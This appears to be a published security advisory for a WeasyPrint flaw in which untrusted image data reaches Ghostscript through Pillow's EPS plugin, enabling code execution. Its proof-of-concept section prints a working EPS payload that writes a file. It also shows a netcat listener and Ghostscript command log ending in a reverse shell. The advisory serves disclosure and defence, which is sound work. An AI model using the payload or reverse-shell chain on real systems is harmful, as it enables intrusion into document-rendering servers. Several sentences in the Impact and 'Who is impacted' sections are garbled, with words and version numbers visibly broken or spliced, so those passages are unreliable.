---
id: "ghsa-r543-q48m-4c9j"
title: "GHSA-r543-q48m-4c9j: WeasyPrint: EPS images reach the Ghostscript interpreter resulting in RCE"
aliases:
  - "GHSA-r543-q48m-4c9j"
  - "CVE-2026-106443"
order: 79738992
ghsa:
  id: "GHSA-r543-q48m-4c9j"
  severity: "HIGH"
  published: "2026-10-07T18:05:49Z"
  modified: "2026-10-07T18:05:49Z"
  ecosystems:
    - "PyPI"
  packages:
    - "WeasyPrint"
  cwes:
    - "CWE-20"
---

# GHSA-r543-q48m-4c9j: WeasyPrint: EPS images reach the Ghostscript interpreter resulting in RCE

| Field | Value |
| --- | --- |
| Advisory | GHSA-r543-q48m-4c9j |
| Aliases | CVE-2026-106443 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-20](https://cwe.mitre.org/data/definitions/20.html) |
| Published | 2026-10-07T18:05:49Z |
| Modified | 2026-10-07T18:05:49Z |
| Reviewed by GitHub | 2026-10-07T18:05:49Z |
| Published by NVD | 2026-10-06T19:18:13Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | WeasyPrint | introduced 0, fixed 70.0 | \<= 69.0 |

## Details

##### Summary

This was found during a pentest, funded by the NLNnet foundation, conducted by Stefan Vink from Radically Open Security and the only High issue found. 

WeasyPrint passes fetched image bytes directly to Pillow's generic format dispatcher without restricting the input format. When Ghostscript is installed on the host, Pillow's EpsImagePlugin invokes it to rasterize attacker-controlled EPS/PS input. Any content that can supply an image to WeasyPrint (an  URL, CSS image value, SVG image reference, or data URI) can therefore drive untrusted PostScript into an external interpreter. On hosts running a Ghostscript version with a known -dSAFER bypass, this yields remote code execution.

##### Details

The image pipeline reads an external response and hands the raw bytes to Pillow's format-agnostic Image.open, with no allowlist of safe raster formats:

with fetch(url_fetcher, url) as response:
    bytestring = response.read()
    mime_type = forced_mime_type or response.content_type

...

pillow_image = Image.open(BytesIO(bytestring))

Pillow selects the handler from the byte signature. For EPS/PS input it selects PIL.EpsImagePlugin, which invokes Ghostscript to rasterize the input when a Ghostscript executable is available. Modern Ghostscript builds may run with -dSAFER, but that does not remove the interpreter boundary — it only constrains it, and multiple CVEs have bypassed it.

The defect in WeasyPrint is that it dispatches untrusted bytes to a format handler capable of invoking an external interpreter, without first validating that the input is a format whose safe handling WeasyPrint can guarantee.

- Input: an image URL in , a CSS image value, an SVG image reference, or a data URI.
- Sink: the Ghostscript invocation inside Pillow's PIL.EpsImagePlugin, reached from weasyprint/images.py:287-327.

##### Missing guards:

- No allowlist limits image input to safe raster formats (e.g. PNG, JPEG, WebP) before Pillow's format dispatch.
- No interpreter-specific CPU, memory, filesystem, or process-isolation guard exists in this path.

Hosts without Ghostscript installed do not reach the EPS rasterization path; that is an environment dependency, not an input-format guard within WeasyPrint.

##### PoC

1. Construct a minimal EPS payload that proves the Ghostscript subprocess executes attacker-supplied PostScript. The following 201-byte payload writes a marker file:

postscript
%!PS-Adobe-3.0 EPSF-3.0
%%BoundingBox: 0 0 100 100
(/tmp/test-marker.txt) (w) file
dup (test_GHOSTSCRIPT_MARKER\n) writestring
closefile
0.5 setgray 0 0 100 100 rectfill
showpage
%%EOF

1. The path /tmp/test-marker.txt is illustrative; a hardened reproduction writes the marker into a unique mode-0700 directory created with tempfile.mkdtemp. The write destination exists only to prove the Ghostscript subprocess executed user-supplied PostScript.
2. Embed the payload in a data\:image/x-eps;base64,... URI inside an  element and render the document with WeasyPrint. The run requires no shell, network, reverse shell, or deployment endpoint.
3. Observe the outcome: record the Ghostscript version, the render return code, the generated PDF size, and the private marker file contents. On Ghostscript 10.05.1 this was constrained to the bounded file write above.
4. To confirm the full RCE chain, a down-rev Ghostscript 10.03.0 was invoked directly with the CVE-2024-29510 payload while a netcat listener ran on 127.0.0.1:4444. The Ghostscript subprocess connected back and dropped into an interactive shell within a 30-second window:

$ nc -lvnp 4444 127.0.0.1 &
Ncat: Version 7.94 ( https://nmap.org/ncat )
Ncat: Listening on 127.0.0.1:4444

\$ gs -dSAFER -dBATCH -dNOPAUSE -dPARANOIDSAFER -sDEVICE=ppmraw \
    -sOutputFile=/dev/null - < cve-2024-29510_payload.eps
...
Ncat: Connection from 127.0.0.1:51884.
bash: cannot set terminal process group (261755): Inappropriate ioctl for device
bash: no job control in this shell
tester@host:~\$

4. A host without Ghostscript installed does not reach the EPS rasterization path.

##### Impact

This is a remote code execution vulnerability (via untrusted-input-to-external-interpreter dispatch).

- Rendering untrusted EPS through WeasyPrint on a host with Ghostscript installed executes attacker-controlled PostScript. On Ghostscript 10.05.1 the effded file write.
- On a host running a Ghostscript version with a known -dSAFER bypass, the same input path yields full remote code execution — demonstrated with CVE-2024.03.0, which is still shipped in many LTS and end-of-life branches.
- The unconditional defect in WeasyPrint is the missing image-format allowlist, which is what makes the interpreter reachable from untrusted input.

##### Who is impacted: 

Any deployment that renders untrusted or partially-untrusted HTML/CSS/SVG through WeasyPrint on a host where Ghostscript is installed along combination on general-purpose document-rendering servers.

## References

- WEB: <https://github.com/Kozea/WeasyPrint/security/advisories/GHSA-r543-q48m-4c9j>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-106443>
- WEB: <https://github.com/Kozea/WeasyPrint/commit/39cd37ce1610bd890388e26591c569db1cbab542>
- PACKAGE: <https://github.com/Kozea/WeasyPrint>
- WEB: <https://github.com/Kozea/WeasyPrint/releases/tag/v70.0>
